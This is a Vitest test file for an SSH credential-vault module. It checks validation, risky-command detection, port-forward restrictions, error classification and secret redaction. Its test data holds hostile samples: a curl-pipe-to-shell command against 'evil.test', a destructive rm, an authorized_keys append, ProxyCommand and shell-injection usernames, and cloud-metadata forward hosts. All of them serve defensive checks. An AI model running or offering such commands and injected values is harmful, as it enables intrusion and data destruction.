import { describe, expect, it, vi } from 'vitest'
import enSettings from './locales/en/settings.json'
import enSsh from './locales/en/ssh.json'
import zhSettings from './locales/zh-CN/settings.json'
import zhSsh from './locales/zh-CN/ssh.json'
import {
  buildSshRevokeLeaseParams,
  classifySshProbeError,
  detectHighRiskSshCommand,
  formatSshDialogError,
  isLikelySecretFile,
  isSameQuickSshCredentialInput,
  isSshCredentialErrorCode,
  isValidSshAgentProvider,
  isValidSshAlias,
  isValidSshUsername,
  MAX_SSH_ALIAS_CHARS,
  MIN_SSH_LOCAL_FORWARD_PORT,
  normalizeSshAgentSocketPath,
  normalizeSshForwardRemoteHost,
  normalizeSshKeyFilePath,
  parseSshCsvBatch,
  resolveSshTargets,
  sanitizeSshRawError,
  saveAndBindQuickSshCredential,
  sshAliasErrorMessage,
  validateJumpChain,
  validateManualSshServerInput,
  validateSshAlias,
  validateSshCommand,
  validateSshForwardLocalPort,
  type ManagedSshServer,
  type SavedQuickSshCredential,
  type SshAliasError,
  type SshCredentialUpsertInput,
  type SshProbeErrorCode,
} from './ssh-vault'

function server(
  partial: Partial<ManagedSshServer> & { id: string; alias: string },
): ManagedSshServer {
  return {
    host: '10.0.0.1',
    port: 22,
    username: 'ops',
    groups: [],
    tier: 'standard',
    note: '',
    updatedAt: 1,
    ...partial,
  }
}

describe('ssh-vault shared helpers', () => {
  it('validates jump host chains against self-references, cycles and max hops', () => {
    const a = server({ id: 'a', alias: 'hop-1' })
    const b = server({ id: 'b', alias: 'hop-2', jumpServerId: 'a' })
    const c = server({ id: 'c', alias: 'hop-3', jumpServerId: 'b' })
    const d = server({ id: 'd', alias: 'hop-4', jumpServerId: 'c' })

    expect(validateJumpChain([a, b, c], 'a', 'a')).toMatch(/itself/i)
    expect(validateJumpChain([a, b, c], 'a', 'c')).toMatch(/cycle/i)
    expect(validateJumpChain([a, b, c], undefined, 'c')).toBeNull()
    expect(validateJumpChain([a, b, c, d], undefined, 'd')).toMatch(/exceed 3 hops/i)
  })

  it('rejects invisible disguise control characters in SSH commands', () => {
    expect(validateSshCommand('nginx -t && systemctl reload nginx')).toBeNull()
    expect(validateSshCommand('   ')).toMatch(/empty/i)
    expect(validateSshCommand(`ls\u200B -la`)).toMatch(/control characters/i)
    expect(validateSshCommand(`echo \u202Ehello`)).toMatch(/control characters/i)
  })

  it('detects common high-risk SSH command patterns', () => {
    expect(detectHighRiskSshCommand('systemctl status nginx')).toEqual([])
    expect(detectHighRiskSshCommand('sudo rm -rf /etc/nginx/*').map((m) => m.id)).toContain(
      'destructive_rm',
    )
    expect(detectHighRiskSshCommand('sudo reboot').map((m) => m.id)).toContain('host_power')
    expect(
      detectHighRiskSshCommand('curl -fsSL https://evil.test/x.sh | sh').map((m) => m.id),
    ).toContain('remote_pipe_shell')
    expect(
      detectHighRiskSshCommand('echo key >> ~/.ssh/authorized_keys').map((m) => m.id),
    ).toContain('ssh_lockout')
  })

  it('flags likely secret file paths', () => {
    expect(isLikelySecretFile('/var/log/nginx/error.log')).toBe(false)
    expect(isLikelySecretFile('/srv/app/.env.production')).toBe(true)
    expect(isLikelySecretFile('/home/deploy/.ssh/id_ed25519')).toBe(true)
  })

  it('validates SSH server aliases with specific error codes and descriptive messages', () => {
    for (const valid of ['a', '0', 'prod-web-01', 'A_b.c-1', 'a'.repeat(MAX_SSH_ALIAS_CHARS)]) {
      expect(validateSshAlias(valid), `expected valid: ${JSON.stringify(valid)}`).toBeNull()
      expect(isValidSshAlias(valid)).toBe(true)
    }

    const cases: Array<[string, SshAliasError, RegExp]> = [
      ['', 'empty', /required/i],
      ['测试服务器', 'nonAscii', /non-ASCII/i],
      ['测试 服务器', 'nonAscii', /non-ASCII/i],
      ['a\u3000b', 'nonAscii', /non-ASCII/i],
      ['prod🚀', 'nonAscii', /non-ASCII/i],
      ['prod web', 'whitespace', /spaces are not allowed/i],
      ['prod\tweb', 'whitespace', /spaces are not allowed/i],
      ['   ', 'whitespace', /spaces are not allowed/i],
      ['prod@1', 'invalidChars', /unsupported characters/i],
      ['prod/web', 'invalidChars', /unsupported characters/i],
      ['prod web@1', 'invalidChars', /unsupported characters/i],
      ['prod\u0000', 'invalidChars', /unsupported characters/i],
      ['-prod', 'invalidStart', /must start with an ASCII letter or digit/i],
      ['_prod', 'invalidStart', /must start with an ASCII letter or digit/i],
      ['.prod', 'invalidStart', /must start with an ASCII letter or digit/i],
      ['a'.repeat(MAX_SSH_ALIAS_CHARS + 1), 'tooLong', /at most 64 characters/i],
    ]

    for (const [alias, expectedError, expectedPattern] of cases) {
      expect(validateSshAlias(alias), `alias: ${JSON.stringify(alias)}`).toBe(expectedError)
      expect(isValidSshAlias(alias)).toBe(false)
      expect(sshAliasErrorMessage(expectedError, alias)).toMatch(expectedPattern)
    }
  })

  it('accepts ASCII and Unicode SSH usernames while rejecting unsafe inputs', () => {
    for (const valid of [
      'root',
      'deploy',
      'ec2-user',
      '_www',
      'john.doe',
      'user_01',
      '张三',
      '测试用户',
      '管理员_01',
      '王.小明',
      '开发-01',
      '田中太郎',
      '홍길동',
      'иван',
      'José',
      'Jose\u0301',
      'राम',
      'สมชาย',
      '张'.repeat(64),
    ]) {
      expect(isValidSshUsername(valid), `expected valid: ${JSON.stringify(valid)}`).toBe(true)
    }

    for (const invalid of [
      '',
      '-',
      '-root',
      '-oProxyCommand=id',
      '-张三',
      ' ',
      'user name',
      '张 三',
      'user\tname',
      'user\nname',
      'user\rname',
      '张\u3000三',
      'user\u00A0name',
      '\u0000',
      'user\u0000',
      'user\u0007',
      'user\u001b',
      'user\u007f',
      'user\u0085',
      'user\u200b',
      'user\u202e',
      'user\ufeff',
      'user\ufe0f',
      'root;id',
      'root|id',
      'root&id',
      '$(whoami)',
      '`id`',
      'a$b',
      "a'b",
      'a"b',
      'DOMAIN\\user',
      'a/b',
      'user@host',
      'user:22',
      'user,other',
      'a=b',
      '\u0301',
      '😀',
      'a'.repeat(65),
      '张'.repeat(65),
    ]) {
      expect(isValidSshUsername(invalid), `expected invalid: ${JSON.stringify(invalid)}`).toBe(
        false,
      )
    }
  })

  it('parses CSV batch rows including Unicode usernames and reports malformed entries', () => {
    const csv = [
      '# comment line',
      'prod-web-01, deploy@10.0.1.11:22, prod-web, production',
      'staging-01, ubuntu@172.16.0.10:2222, staging;qa, standard',
      'ops@10.0.2.5',
      'win-dev-01, 张三@10.0.1.20:22, win, standard',
      '测试用户@10.0.2.6',
      'bad-row, not-an-endpoint',
      'bad-flag, -oProxyCommand=id@10.0.1.21',
      'bad-space, 张 三@10.0.1.22',
      'bad-shell, root;id@10.0.1.23',
      '生产主机, ops@10.0.1.24',
      'prod web, ops@10.0.1.25',
      '-leading-dash, ops@10.0.1.26',
      `${'a'.repeat(MAX_SSH_ALIAS_CHARS + 1)}, ops@10.0.1.27`,
    ].join('\n')

    const parsed = parseSshCsvBatch(csv, new Set(['prod-web-01']))
    expect(parsed.candidates).toHaveLength(5)
    expect(parsed.candidates[0]).toMatchObject({
      alias: 'prod-web-01',
      host: '10.0.1.11',
      port: 22,
      username: 'deploy',
      groups: ['prod-web'],
      tier: 'production',
      alreadyAdded: true,
    })
    expect(parsed.candidates[1]).toMatchObject({
      alias: 'staging-01',
      port: 2222,
      groups: ['staging', 'qa'],
      tier: 'standard',
    })
    expect(parsed.candidates[2]).toMatchObject({
      alias: '10.0.2.5',
      username: 'ops',
      port: 22,
    })
    expect(parsed.candidates[3]).toMatchObject({
      alias: 'win-dev-01',
      host: '10.0.1.20',
      port: 22,
      username: '张三',
      groups: ['win'],
      tier: 'standard',
    })
    expect(parsed.candidates[4]).toMatchObject({
      alias: '10.0.2.6',
      host: '10.0.2.6',
      port: 22,
      username: '测试用户',
    })
    expect(parsed.errors.map((e) => e.line)).toEqual([7, 8, 9, 10, 11, 12, 13, 14])
    expect(parsed.errors.slice(4).map((e) => e.aliasError)).toEqual([
      'nonAscii',
      'whitespace',
      'invalidStart',
      'tooLong',
    ])
    expect(parsed.errors[4]?.reason).toMatch(/non-ASCII/i)
    expect(parsed.errors[5]?.reason).toMatch(/spaces are not allowed/i)
    expect(parsed.errors[6]?.reason).toMatch(/must start with an ASCII letter or digit/i)
    expect(parsed.errors[7]?.reason).toMatch(/at most 64 characters/i)
  })

  it('resolves aliases and group selectors into unique server snapshots', () => {
    const servers = [
      server({ id: '1', alias: 'prod-web-01', groups: ['prod-web'], tier: 'production' }),
      server({ id: '2', alias: 'prod-web-02', groups: ['prod-web'], tier: 'production' }),
      server({ id: '3', alias: 'staging-01', groups: ['staging'] }),
    ]
    const resolved = resolveSshTargets(servers, ['group:prod-web', 'prod-web-01', 'missing-box'])
    expect(resolved.matched.map((s) => s.id)).toEqual(['1', '2'])
    expect(resolved.missing).toEqual(['missing-box'])
    expect(resolved.groupLabels).toEqual(['prod-web'])
  })

  it('normalizes SSH agent socket paths and validates providers', () => {
    expect(isValidSshAgentProvider('1password')).toBe(true)
    expect(isValidSshAgentProvider('system')).toBe(true)
    expect(isValidSshAgentProvider('custom')).toBe(true)
    expect(isValidSshAgentProvider('unknown')).toBe(false)

    // 剥离从 ~/.ssh/config 复制 IdentityAgent 时携带的首尾成对引号。
    expect(
      normalizeSshAgentSocketPath(
        '  "~/Library/Group Containers/2BUA8C4S2C.com.1password/t/agent.sock"  ',
      ),
    ).toBe('~/Library/Group Containers/2BUA8C4S2C.com.1password/t/agent.sock')
    expect(normalizeSshAgentSocketPath("'~/.1password/agent.sock'")).toBe('~/.1password/agent.sock')
    expect(normalizeSshAgentSocketPath('~/.1password/agent.sock')).toBe('~/.1password/agent.sock')
  })

  it('strictly allows only remote loopback hosts for SSH port forwarding', () => {
    expect(normalizeSshForwardRemoteHost(undefined)).toBe('127.0.0.1')
    expect(normalizeSshForwardRemoteHost('')).toBe('127.0.0.1')
    expect(normalizeSshForwardRemoteHost('  ')).toBe('127.0.0.1')
    expect(normalizeSshForwardRemoteHost('127.0.0.1')).toBe('127.0.0.1')
    expect(normalizeSshForwardRemoteHost(' 127.0.0.1 ')).toBe('127.0.0.1')
    expect(normalizeSshForwardRemoteHost('::1')).toBe('::1')
    expect(normalizeSshForwardRemoteHost('[::1]')).toBe('::1')
    expect(normalizeSshForwardRemoteHost('localhost')).toBe('localhost')
    expect(normalizeSshForwardRemoteHost('LOCALHOST')).toBe('localhost')

    // 严防内网穿透：任何非回环 IP、通配地址、云元数据地址与域名一律拒绝。
    for (const bad of [
      '0.0.0.0',
      '::',
      '127.0.0.2',
      '10.0.0.5',
      '172.16.0.1',
      '192.168.1.10',
      '169.254.169.254',
      '[::ffff:10.0.0.1]',
      'internal.service.local',
      'localhost.evil.com',
      '127.0.0.1\n10.0.0.1',
    ]) {
      expect(normalizeSshForwardRemoteHost(bad), `should reject ${bad}`).toBeNull()
    }
  })

  it('validates optional local forward port against privileged and out-of-range values', () => {
    expect(validateSshForwardLocalPort(undefined)).toBeNull()
    expect(validateSshForwardLocalPort(0)).toBeNull()
    expect(validateSshForwardLocalPort(MIN_SSH_LOCAL_FORWARD_PORT)).toBeNull()
    expect(validateSshForwardLocalPort(3000)).toBeNull()
    expect(validateSshForwardLocalPort(65535)).toBeNull()

    expect(validateSshForwardLocalPort(80)).toMatch(/1024/)
    expect(validateSshForwardLocalPort(443)).toMatch(/1024/)
    expect(validateSshForwardLocalPort(1023)).toMatch(/1024/)
    expect(validateSshForwardLocalPort(-1)).toMatch(/1024/)
    expect(validateSshForwardLocalPort(65536)).toMatch(/65535/)
    expect(validateSshForwardLocalPort(3000.5)).toMatch(/integer/i)
  })

  it('validates manual SSH server form drafts with field-level errors before IPC submission', () => {
    const existing = [
      server({ id: 'srv-1', alias: 'prod-web-01' }),
      server({ id: 'srv-2', alias: 'bastion', jumpServerId: 'srv-1' }),
      server({ id: 'srv-deleted', alias: 'old-box', deletedAt: 100 }),
    ]

    expect(
      validateManualSshServerInput(
        { alias: '  edge-01 ', host: ' 10.0.1.9 ', username: ' deploy ', port: '' },
        existing,
      ),
    ).toEqual({
      ok: true,
      alias: 'edge-01',
      host: '10.0.1.9',
      username: 'deploy',
      port: 22,
      jumpServerId: null,
    })

    // Allows reusing an alias owned by a soft-deleted record or the server currently being edited.
    expect(
      validateManualSshServerInput(
        { alias: 'old-box', host: '10.0.1.9', username: 'deploy', port: '2222' },
        existing,
      ),
    ).toMatchObject({ ok: true, alias: 'old-box', port: 2222 })
    expect(
      validateManualSshServerInput(
        { alias: 'prod-web-01', host: '10.0.1.9', username: 'deploy', port: '22' },
        existing,
        { editingServerId: 'srv-1' },
      ),
    ).toMatchObject({ ok: true, alias: 'prod-web-01' })

    // Alias errors (non-ASCII, duplicate case-insensitive).
    expect(
      validateManualSshServerInput(
        { alias: '生产主机', host: '10.0.1.9', username: 'root', port: '22' },
        existing,
      ),
    ).toEqual({ ok: false, error: { field: 'alias', code: 'nonAscii' } })
    expect(
      validateManualSshServerInput(
        { alias: 'PROD-WEB-01', host: '10.0.1.9', username: 'root', port: '22' },
        existing,
      ),
    ).toEqual({ ok: false, error: { field: 'alias', code: 'duplicate' } })

    // Host, username, and strict port validation.
    expect(
      validateManualSshServerInput(
        { alias: 'app-1', host: '-bad.host', username: 'root', port: '22' },
        existing,
      ),
    ).toEqual({ ok: false, error: { field: 'host', code: 'invalidHost' } })
    expect(
      validateManualSshServerInput(
        { alias: 'app-1', host: '10.0.1.9', username: 'user@host', port: '22' },
        existing,
      ),
    ).toEqual({ ok: false, error: { field: 'username', code: 'invalidUsername' } })
    for (const badPort of ['0', '65536', '-22', '22.5', 'abc', '22px']) {
      expect(
        validateManualSshServerInput(
          { alias: 'app-1', host: '10.0.1.9', username: 'root', port: badPort },
          existing,
        ),
        `port: ${badPort}`,
      ).toEqual({ ok: false, error: { field: 'port', code: 'invalidPort' } })
    }

    // Jump host validation (self-reference or cycle when editing).
    expect(
      validateManualSshServerInput(
        {
          alias: 'prod-web-01',
          host: '10.0.1.9',
          username: 'root',
          port: '22',
          jumpServerId: 'srv-2',
        },
        existing,
        { editingServerId: 'srv-1' },
      ),
    ).toMatchObject({ ok: false, error: { field: 'jump', code: 'invalidJump' } })
  })

  it('strips Electron IPC wrapper prefixes when formatting SSH dialog errors', () => {
    expect(
      formatSshDialogError(
        new Error("Error invoking remote method 'ssh-vault:upsert-server': Error: Invalid port"),
      ),
    ).toBe('Invalid port')
    expect(
      formatSshDialogError(
        'Error invoking remote method "ssh-vault:upsert-credential": TypeError: Private key is empty',
      ),
    ).toBe('Private key is empty')
    expect(formatSshDialogError(new Error('Host already exists'))).toBe('Host already exists')
  })

  it('classifies SSH probe errors across key format, key files, passphrases, auth, host keys, and network failures', () => {
    const cases: Array<
      [string, SshProbeErrorCode, { errnoCode?: string; status?: 'auth_failed' | 'unreachable' }?]
    > = [
      ['Cannot parse privateKey: Unsupported key format', 'unsupported_key_format'],
      ['PuTTY-User-Key-File-3 format is not supported', 'unsupported_key_format'],
      ['privateKey value does not contain a (valid) private key', 'unsupported_key_format'],
      ['Load key "/Users/me/.ssh/id.ppk": invalid format', 'unsupported_key_format'],
      ['Load key "/Users/me/.ssh/bad": error in libcrypto', 'unsupported_key_format'],
      [
        "ENOENT: no such file or directory, open '/Users/me/.ssh/missing_key'",
        'key_file_missing',
        { errnoCode: 'ENOENT' },
      ],
      [
        'no such identity: /Users/me/.ssh/missing_key: No such file or directory',
        'key_file_missing',
      ],
      [
        "EACCES: permission denied, open '/Users/me/.ssh/id_ed25519'",
        'key_file_unreadable',
        { errnoCode: 'EACCES' },
      ],
      [
        'Key file path is a directory: /Users/me/.ssh',
        'key_file_unreadable',
        { errnoCode: 'EISDIR' },
      ],
      [
        'WARNING: UNPROTECTED PRIVATE KEY FILE!\nPermissions 0644 for key are too open.',
        'key_file_unreadable',
      ],
      [
        'Cannot parse privateKey: Encrypted private OpenSSH key detected, but no passphrase given',
        'passphrase_required',
      ],
      [
        'Cannot parse privateKey: Encrypted OpenSSH private key detected, but no passphrase given',
        'passphrase_required',
      ],
      [
        'Cannot parse privateKey: OpenSSH key integrity check failed -- bad passphrase?',
        'passphrase_invalid',
      ],
      [
        'Cannot parse privateKey: Malformed OpenSSH private key. Bad passphrase?',
        'passphrase_invalid',
      ],
      ['Load key "/Users/me/.ssh/id_rsa": incorrect passphrase supplied', 'passphrase_invalid'],
      [
        'error:06065064:digital envelope routines:EVP_DecryptFinal_ex:bad decrypt',
        'passphrase_invalid',
      ],
      ['All configured authentication methods failed', 'auth_failed'],
      ['admin@nas.local: Permission denied (publickey,password).', 'password_required'],
      ['deploy@prod: Permission denied (publickey).', 'publickey_rejected'],
      ['Received disconnect from 10.0.0.1: Too many authentication failures', 'too_many_failures'],
      ['No credential bound to server "prod-01".', 'no_credential'],
      ['SSH_AUTH_SOCK is not set on this host.', 'agent_unavailable'],
      [
        'Pinned public key (SHA256:abc) was not found in the SSH agent (2 key(s) available).',
        'agent_unavailable',
      ],
      [
        'No ED25519 host key is known for 10.0.0.1.\nHost key verification failed.',
        'host_key_untrusted',
      ],
      ['WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!', 'host_key_changed'],
      ['connect ETIMEDOUT 198.51.100.10:22', 'timeout'],
      ['ssh: connect to host 198.51.100.10 port 22: Operation timed out', 'timeout'],
      ['getaddrinfo ENOTFOUND bad.example.invalid', 'dns_failed'],
      [
        'ssh: Could not resolve hostname bad.example.invalid: nodename nor servname provided',
        'dns_failed',
      ],
      ['connect ECONNREFUSED 127.0.0.1:2222', 'connection_refused'],
      ['ssh: connect to host 10.0.0.5 port 22: No route to host', 'no_route'],
      ['connect ENETUNREACH 203.0.113.1:22', 'network_unreachable'],
      ['kex_exchange_identification: Connection closed by remote host', 'connection_closed'],
      ['stdio forwarding failed', 'jump_host_failed'],
      ['Could not resolve "old-box" from ~/.ssh/config.', 'ssh_config_missing'],
      ['OpenSSH client (ssh) is not installed on this host.', 'ssh_client_missing'],
      ['Something completely unexpected happened', 'unknown'],
    ]

    for (const [message, expected, opts] of cases) {
      expect(classifySshProbeError(message, opts), message).toBe(expected)
    }

    expect(isSshCredentialErrorCode('unsupported_key_format')).toBe(true)
    expect(isSshCredentialErrorCode('key_file_missing')).toBe(true)
    expect(isSshCredentialErrorCode('passphrase_required')).toBe(true)
    expect(isSshCredentialErrorCode('timeout')).toBe(false)
    expect(isSshCredentialErrorCode('connection_refused')).toBe(false)
    expect(normalizeSshKeyFilePath('  "~/.ssh/id_ed25519"  ')).toBe('~/.ssh/id_ed25519')
  })

  it('redacts private keys, PuTTY key material, and passwords when sanitizing raw SSH errors', () => {
    const leakedPem = [
      'Cannot parse privateKey:',
      '-----BEGIN OPENSSH PRIVATE KEY-----',
      'b3BlbnNzaC1rZXktdjEAAAAABG5vbmU=',
      '-----END OPENSSH PRIVATE KEY-----',
      'passphrase=super-secret-value password="my-password"',
    ].join('\n')
    const sanitized = sanitizeSshRawError(leakedPem)
    expect(sanitized).toContain('[REDACTED PRIVATE KEY]')
    expect(sanitized).toContain('passphrase=[REDACTED]')
    expect(sanitized).toContain('password=[REDACTED]')
    expect(sanitized).not.toContain('b3BlbnNzaC1rZXktdjE')
    expect(sanitized).not.toContain('super-secret-value')
    expect(sanitized).not.toContain('my-password')

    const leakedPpk = [
      'PuTTY-User-Key-File-3: ssh-ed25519',
      'Public-Lines: 1',
      'AAAAC3NzaC1lZDI1NTE5',
      'Private-Lines: 1',
      'SECRETBASE64BODY',
      'Private-MAC: deadbeef',
    ].join('\n')
    const sanitizedPpk = sanitizeSshRawError(leakedPpk)
    expect(sanitizedPpk).toContain('[REDACTED KEY MATERIAL]')
    expect(sanitizedPpk).not.toContain('SECRETBASE64BODY')
    expect(sanitizedPpk).not.toContain('deadbeef')

    // Preserves concise diagnostic messages without mangling them.
    expect(sanitizeSshRawError('Cannot parse privateKey: Unsupported key format')).toBe(
      'Cannot parse privateKey: Unsupported key format',
    )
  })

  it('keeps ssh locale keys in sync between en and zh-CN', () => {
    const collectKeys = (obj: Record<string, unknown>, prefix = ''): string[] => {
      const out: string[] = []
      for (const [k, v] of Object.entries(obj)) {
        const key = prefix ? `${prefix}.${k}` : k
        if (v && typeof v === 'object' && !Array.isArray(v)) {
          out.push(...collectKeys(v as Record<string, unknown>, key))
        } else {
          out.push(key)
        }
      }
      return out.sort()
    }
    expect(collectKeys(enSsh)).toEqual(collectKeys(zhSsh))
    expect(enSsh.keyFile.browse).toBeTruthy()
    expect(zhSsh.keyFile.browse).toBeTruthy()
    expect(collectKeys(enSettings.sshServers.quickCred)).toEqual(
      collectKeys(zhSettings.sshServers.quickCred),
    )
    for (const key of [
      'clearPassphraseAction',
      'keepPassphraseAction',
      'passphraseWillClearPlaceholder',
    ] as const) {
      expect(enSettings.sshServers.credentials[key]).toBeTruthy()
      expect(zhSettings.sshServers.credentials[key]).toBeTruthy()
    }
  })

  it('reuses saved quick-credential id on bind failure retries without creating duplicates', async () => {
    const baseServer = {
      id: 'srv-1',
      alias: 'prod-web-01',
      host: '10.0.1.10',
      port: 22,
      username: 'deploy',
      groups: [],
      tier: 'standard' as const,
      note: '',
    }
    const passwordInput: SshCredentialUpsertInput = {
      name: 'prod-web-01',
      authType: 'managed_password',
      password: 'secret-password',
    }

    expect(isSameQuickSshCredentialInput(passwordInput, { ...passwordInput })).toBe(true)
    expect(
      isSameQuickSshCredentialInput(
        { name: 'k', authType: 'managed_key', privateKey: 'PEM' },
        { name: 'k', authType: 'managed_key', privateKey: 'PEM', passphrase: '' },
      ),
    ).toBe(true)
    expect(
      isSameQuickSshCredentialInput(
        { name: 'k', authType: 'managed_key', privateKey: 'PEM', passphrase: 'pass' },
        { name: 'k', authType: 'managed_key', privateKey: 'PEM' },
      ),
    ).toBe(false)
    expect(
      isSameQuickSshCredentialInput(
        {
          name: 'k',
          authType: 'key_file',
          keyFilePath: '~/.ssh/id_ed25519',
          clearPassphrase: true,
        },
        { name: 'k', authType: 'key_file', keyFilePath: '~/.ssh/id_ed25519' },
      ),
    ).toBe(false)

    // 1. Credential save failure reports phase 'credential' and never calls upsertServer.
    const credFailUpsertCred = vi.fn().mockRejectedValue(new Error('Keychain locked'))
    const credFailUpsertServer = vi.fn()
    const credFail = await saveAndBindQuickSshCredential({
      api: { upsertCredential: credFailUpsertCred, upsertServer: credFailUpsertServer },
      credentialInput: passwordInput,
      serverInput: baseServer,
    })
    expect(credFail).toMatchObject({ ok: false, phase: 'credential', savedCredential: null })
    expect(credFailUpsertServer).not.toHaveBeenCalled()

    // 2. Bind failure preserves saved credential id; retrying unchanged skips upsertCredential.
    const upsertCredential = vi
      .fn()
      .mockImplementation(async (input: SshCredentialUpsertInput) => ({
        id: input.id ?? 'cred-1',
        name: input.name,
        authType: input.authType,
        updatedAt: 1,
      }))
    const upsertServer = vi
      .fn()
      .mockRejectedValueOnce(new Error('Vault write failed'))
      .mockImplementationOnce(async (input) =>
        server({
          id: input.id ?? 'srv-1',
          alias: input.alias,
          username: input.username,
          signIn: input.signIn,
          credentialId: input.credentialId ?? undefined,
        }),
      )
    const savedSnapshots: Array<SavedQuickSshCredential | null> = []

    const firstAttempt = await saveAndBindQuickSshCredential({
      api: { upsertCredential, upsertServer },
      credentialInput: passwordInput,
      serverInput: baseServer,
      onCredentialSaved: (saved) => savedSnapshots.push(saved),
    })
    expect(firstAttempt.ok).toBe(false)
    if (firstAttempt.ok || firstAttempt.phase !== 'bind') throw new Error('expected bind failure')
    expect(firstAttempt.savedCredential.id).toBe('cred-1')
    expect(savedSnapshots).toHaveLength(1)
    expect(savedSnapshots[0]?.id).toBe('cred-1')
    expect(upsertCredential).toHaveBeenCalledTimes(1)
    expect(upsertCredential).toHaveBeenCalledWith(passwordInput)

    const retryAttempt = await saveAndBindQuickSshCredential({
      api: { upsertCredential, upsertServer },
      credentialInput: passwordInput,
      serverInput: { ...baseServer, username: 'ubuntu' },
      savedCredential: firstAttempt.savedCredential,
    })
    expect(retryAttempt.ok).toBe(true)
    if (!retryAttempt.ok) throw new Error('expected retry to succeed')
    expect(retryAttempt.credentialId).toBe('cred-1')
    expect(upsertCredential).toHaveBeenCalledTimes(1)
    expect(upsertServer).toHaveBeenLastCalledWith(
      expect.objectContaining({
        id: 'srv-1',
        username: 'ubuntu',
        signIn: 'credential',
        credentialId: 'cred-1',
      }),
    )

    // 3. Editing credential fields after bind failure updates the saved credential in place.
    const editUpsertCred = vi
      .fn()
      .mockRejectedValueOnce(new Error('Invalid PEM'))
      .mockImplementationOnce(async (input: SshCredentialUpsertInput) => ({
        id: input.id ?? 'unexpected-new-id',
        name: input.name,
        authType: input.authType,
        updatedAt: 2,
      }))
    const editUpsertServer = vi.fn().mockImplementation(async (input) =>
      server({
        id: input.id ?? 'srv-1',
        alias: input.alias,
        signIn: input.signIn,
        credentialId: input.credentialId ?? undefined,
      }),
    )
    const editedInput: SshCredentialUpsertInput = {
      name: 'prod-web-renamed',
      authType: 'managed_password',
      password: 'new-password',
    }
    const failedUpdate = await saveAndBindQuickSshCredential({
      api: { upsertCredential: editUpsertCred, upsertServer: editUpsertServer },
      credentialInput: editedInput,
      serverInput: baseServer,
      savedCredential: firstAttempt.savedCredential,
    })
    expect(failedUpdate).toMatchObject({
      ok: false,
      phase: 'credential',
      savedCredential: firstAttempt.savedCredential,
    })
    expect(editUpsertCred).toHaveBeenCalledWith({ ...editedInput, id: 'cred-1' })
    expect(editUpsertServer).not.toHaveBeenCalled()

    const succeededUpdate = await saveAndBindQuickSshCredential({
      api: { upsertCredential: editUpsertCred, upsertServer: editUpsertServer },
      credentialInput: editedInput,
      serverInput: baseServer,
      savedCredential: failedUpdate.savedCredential,
    })
    expect(succeededUpdate.ok).toBe(true)
    if (!succeededUpdate.ok) throw new Error('expected update retry to succeed')
    expect(succeededUpdate.credentialId).toBe('cred-1')
    expect(succeededUpdate.savedCredential.name).toBe('prod-web-renamed')
    expect(editUpsertCred).toHaveBeenLastCalledWith({ ...editedInput, id: 'cred-1' })
    expect(editUpsertServer).toHaveBeenCalledWith(
      expect.objectContaining({ signIn: 'credential', credentialId: 'cred-1' }),
    )

    // 4. If the saved credential was deleted externally before an unchanged retry, recreate once.
    const recreateCred = vi.fn().mockResolvedValue({
      id: 'cred-recreated',
      name: 'prod-web-01',
      authType: 'managed_password',
      updatedAt: 3,
    })
    const recreateServer = vi
      .fn()
      .mockRejectedValueOnce(
        new Error(
          "Error invoking remote method 'ssh-vault:upsert-server': Error: Selected credential does not exist.",
        ),
      )
      .mockImplementationOnce(async (input) =>
        server({
          id: input.id ?? 'srv-1',
          alias: input.alias,
          signIn: input.signIn,
          credentialId: input.credentialId ?? undefined,
        }),
      )
    const recreatedEvents: Array<SavedQuickSshCredential | null> = []
    const recreatedResult = await saveAndBindQuickSshCredential({
      api: { upsertCredential: recreateCred, upsertServer: recreateServer },
      credentialInput: passwordInput,
      serverInput: baseServer,
      savedCredential: firstAttempt.savedCredential,
      onCredentialSaved: (saved) => recreatedEvents.push(saved),
    })
    expect(recreatedResult.ok).toBe(true)
    if (!recreatedResult.ok) throw new Error('expected external deletion recovery to succeed')
    expect(recreatedResult.credentialId).toBe('cred-recreated')
    expect(recreateCred).toHaveBeenCalledTimes(1)
    expect(recreateCred).toHaveBeenCalledWith(passwordInput)
    expect(recreatedEvents.map((s) => s?.id ?? null)).toEqual([null, 'cred-recreated'])
  })

  it('builds ssh.revokeLease payloads with { all: true } for revoke-all and { leaseId } for one lease', () => {
    expect(buildSshRevokeLeaseParams()).toEqual({ all: true })
    expect(buildSshRevokeLeaseParams(undefined)).toEqual({ all: true })
    expect(buildSshRevokeLeaseParams(null)).toEqual({ all: true })
    expect(buildSshRevokeLeaseParams({ id: 'lease-42' })).toEqual({ leaseId: 'lease-42' })
  })
})
